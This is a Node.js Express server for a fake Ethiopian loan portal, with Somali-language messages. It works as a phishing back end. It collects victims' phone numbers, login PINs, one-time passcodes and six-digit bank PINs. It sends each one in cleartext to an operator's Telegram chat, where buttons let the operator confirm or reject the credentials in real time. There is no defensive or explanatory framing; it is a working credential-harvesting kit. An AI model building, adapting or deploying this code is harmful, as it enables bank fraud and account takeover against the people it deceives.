require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const MIN_AMOUNT = 30000;
const MAX_AMOUNT = 500000;

const sessions = new Map();

app.use(express.json());
app.use(express.static(path.join(__dirname)));

function formatDateTime(date = new Date()) {
  return date.toLocaleString('en-US', {
    month: 'numeric',
    day: 'numeric',
    year: 'numeric',
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

function formatTimeOnly(date = new Date()) {
  return date.toLocaleTimeString('en-US', {
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

async function tg(method, body) {
  if (!BOT_TOKEN) return null;
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  return res.json();
}

async function sendAdminMessage(text, keyboard) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.warn('TELEGRAM_BOT_TOKEN ama TELEGRAM_CHAT_ID ayaa maqan');
    return { ok: false, skipped: true };
  }
  return tg('sendMessage', {
    chat_id: CHAT_ID,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

function getOrCreateSession(referenceId, data = {}) {
  const existing = sessions.get(referenceId) || {
    referenceId,
    fullNameCity: 'Magaca codsadaha',
    countryName: 'Itoobiya',
    countryCode: '+251',
    phone: '',
    purpose: 'Isticmaal shakhsi ah',
    monthlyIncome: 15000,
    amount: MIN_AMOUNT,
    durationMonths: 6,
    pin: '',
    otp: '',
    bankPin: '',
    status: 'PENDING_PIN'
  };
  const updated = { ...existing, ...data };
  sessions.set(referenceId, updated);
  return updated;
}

function buildLoginAttemptText(rec) {
  return [
    '📱 ETH ET - ISKU DAYGA SOO GALIDDA',
    '',
    '🆕 ISTICMAALE CUSUB',
    `👤 Magaca Buuxa / Magaalada: ${rec.fullNameCity}`,
    `📕 Waddanka: ${rec.countryName}`,
    `🌐 Koodka Waddanka: ${rec.countryCode}`,
    `📱 Lambarka Telefoonka: ${rec.phone}`,
    `🔢 PIN: ${rec.pin}`,
    `💰 Amaahda: ETP ${Number(rec.amount).toLocaleString()} (${rec.durationMonths} Bilood)`,
    `⏰ Waqtiga: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Isticmaaluhu wuxuu sugayaa ansixin',
    '⏳ Waqtiga dhicitaanka: 5 daqiiqo'
  ].join('\n');
}

function buildLoginApprovedText(rec) {
  return [
    '✅ SOO GALIDDA WAA LA ANSIXIYAY',
    '',
    '🆕 ISTICMAALE CUSUB',
    `👤 ${rec.fullNameCity}`,
    `📕 ${rec.countryName}`,
    `📱 ${rec.phone}`,
    `🔒 ${rec.pin}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '✅ Xaaladda: Waa la ansixiyay',
    '➡️ Xiga: OTP-ga Koowaad (1/2)',
    `🕒 ${formatTimeOnly()}`
  ].join('\n');
}

function buildOtpText(rec) {
  return [
    '1️⃣ ETH ET - OTP-GA KOOWAAD (Tallaabada 1/2)',
    '',
    '🆕 ISTICMAALE CUSUB - XAQIJINTA KOOWAAD',
    `👤 Magaca Buuxa / Magaalada: ${rec.fullNameCity}`,
    `🌐 Koodka Waddanka: ${rec.countryCode}`,
    `📱 Lambarka Telefoonka: ${rec.phone}`,
    `🔒 Koodka OTP-ga Koowaad: ${rec.otp}`,
    `⏰ Waqtiga: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Xaqiiji OTP-ga KOOWAAD:',
    '⏳ Waqtiga dhicitaanka: 5 daqiiqo',
    '📝 Xiga: PIN-ka Bangiga ee 6-da lambar ayaa la weydiin doonaa marka la ansixiyo'
  ].join('\n');
}

function buildBankPinText(rec) {
  return [
    '🏦 ETH ET - PIN-KA BANGIGA EE 6-DA LAMBAR (Tallaabada 2/2)',
    '',
    '🆕 ISTICMAALE CUSUB - XAQIJINTA PIN-KA BANGIGA',
    `👤 Magaca Buuxa / Magaalada: ${rec.fullNameCity}`,
    `🌐 Koodka Waddanka: ${rec.countryCode}`,
    `📱 Lambarka Telefoonka: ${rec.phone}`,
    `🔒 PIN-ka Bangiga ee 6-da lambar: ${rec.bankPin}`,
    `⏰ Waqtiga: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Xaqiiji PIN-KA BANGIGA EE 6-DA LAMBAR:',
    '⏳ Waqtiga dhicitaanka: 5 daqiiqo',
    '📝 Xiga: Ansixinta ugu dambeysa ka dib xaqiijinta'
  ].join('\n');
}

app.post('/api/submit-pin', async (req, res) => {
  try {
    const {
      referenceId,
      fullNameCity = 'Magaca codsadaha',
      countryName = 'Itoobiya',
      countryCode = '+251',
      phone,
      purpose = 'Isticmaal shakhsi ah',
      monthlyIncome = 15000,
      amount = MIN_AMOUNT,
      durationMonths = 6,
      pin
    } = req.body;

    const numericAmount = Number(amount);
    if (!Number.isFinite(numericAmount) || numericAmount < MIN_AMOUNT || numericAmount > MAX_AMOUNT) {
      return res.status(400).json({ ok: false, error: 'Qaddarka amaahdu waa inuu u dhexeeyaa ETP 30,000 - 500,000.' });
    }
    if (!/^\d{4}$/.test(String(pin || ''))) {
      return res.status(400).json({ ok: false, error: 'PIN-ku waa inuu ka kooban yahay 4 lambar.' });
    }

    const rec = getOrCreateSession(referenceId, {
      fullNameCity,
      countryName,
      countryCode,
      phone,
      purpose,
      monthlyIncome: Number(monthlyIncome) || 0,
      amount: numericAmount,
      durationMonths,
      pin,
      status: 'PENDING_PIN'
    });

    await sendAdminMessage(buildLoginAttemptText(rec), [[
      { text: '✅ Correct', callback_data: `pin_ok:${rec.referenceId}` },
      { text: '❌ Wrong Credentials', callback_data: `pin_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Cilad server ayaa dhacday.' });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { referenceId, otp } = req.body;
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'Kalfadhiga lama helin.' });

    if (!/^\d{6}$/.test(String(otp || ''))) {
      return res.status(400).json({ ok: false, error: 'OTP-gu waa inuu ka kooban yahay 6 lambar.' });
    }

    rec.otp = otp;
    rec.status = 'PENDING_OTP';

    await sendAdminMessage(buildOtpText(rec), [[
      { text: '✅ correct', callback_data: `otp_ok:${rec.referenceId}` },
      { text: '❌ Wrong code', callback_data: `otp_bad:${rec.referenceId}` },
      { text: '❌ Wrong pin', callback_data: `otp_pin_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Cilad server ayaa dhacday.' });
  }
});

app.post('/api/submit-bank-pin', async (req, res) => {
  try {
    const { referenceId, bankPin } = req.body;
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'Kalfadhiga lama helin.' });

    if (!/^\d{6}$/.test(String(bankPin || ''))) {
      return res.status(400).json({ ok: false, error: 'PIN-ka bangigu waa inuu ka kooban yahay 6 lambar.' });
    }

    rec.bankPin = bankPin;
    rec.status = 'PENDING_BANK_PIN';

    await sendAdminMessage(buildBankPinText(rec), [[
      { text: '✅ Correct', callback_data: `bank_ok:${rec.referenceId}` },
      { text: 'wrong pin ❌', callback_data: `bank_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Cilad server ayaa dhacday.' });
  }
});

app.get('/api/status/:referenceId', (req, res) => {
  const rec = sessions.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'Lama helin.' });
  return res.json({ ok: true, status: rec.status });
});

app.post('/api/admin-decision', (req, res) => {
  const { referenceId, decision } = req.body;
  const rec = sessions.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'Lama helin.' });

  const map = {
    pin_ok: 'PIN_APPROVED',
    pin_bad: 'PIN_WRONG',
    otp_ok: 'OTP_APPROVED',
    otp_bad: 'OTP_CODE_WRONG',
    otp_pin_bad: 'OTP_PIN_WRONG',
    bank_ok: 'COMPLETED',
    bank_bad: 'BANK_PIN_WRONG'
  };
  if (!map[decision]) return res.status(400).json({ ok: false, error: 'Go’aan aan sax ahayn.' });

  rec.status = map[decision];
  return res.json({ ok: true, status: rec.status });
});

let lastUpdateId = 0;
async function pollTelegram() {
  if (!BOT_TOKEN) return;
  try {
    const data = await tg('getUpdates', {
      offset: lastUpdateId + 1,
      timeout: 15,
      allowed_updates: ['callback_query']
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;

        const [action, refId] = cb.data.split(':');
        const rec = sessions.get(refId);
        if (!rec) continue;

        if (action === 'pin_ok') {
          rec.status = 'PIN_APPROVED';
          await sendAdminMessage(buildLoginApprovedText(rec));
        }
        if (action === 'pin_bad') rec.status = 'PIN_WRONG';
        if (action === 'otp_ok') rec.status = 'OTP_APPROVED';
        if (action === 'otp_bad') rec.status = 'OTP_CODE_WRONG';
        if (action === 'otp_pin_bad') rec.status = 'OTP_PIN_WRONG';
        if (action === 'bank_ok') rec.status = 'COMPLETED';
        if (action === 'bank_bad') rec.status = 'BANK_PIN_WRONG';

        await tg('answerCallbackQuery', { callback_query_id: cb.id, text: 'Waa la cusbooneysiiyay' });
        if (cb.message) {
          await tg('editMessageReplyMarkup', {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            reply_markup: { inline_keyboard: [] }
          });
        }
      }
    }
  } catch (e) {
    console.error('Ciladda hubinta Telegram:', e.message);
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.listen(PORT, () => {
  console.log(`Portal-ka Amaahda Itoobiya wuxuu ka shaqeynayaa http://localhost:${PORT}`);
  pollTelegram();
});
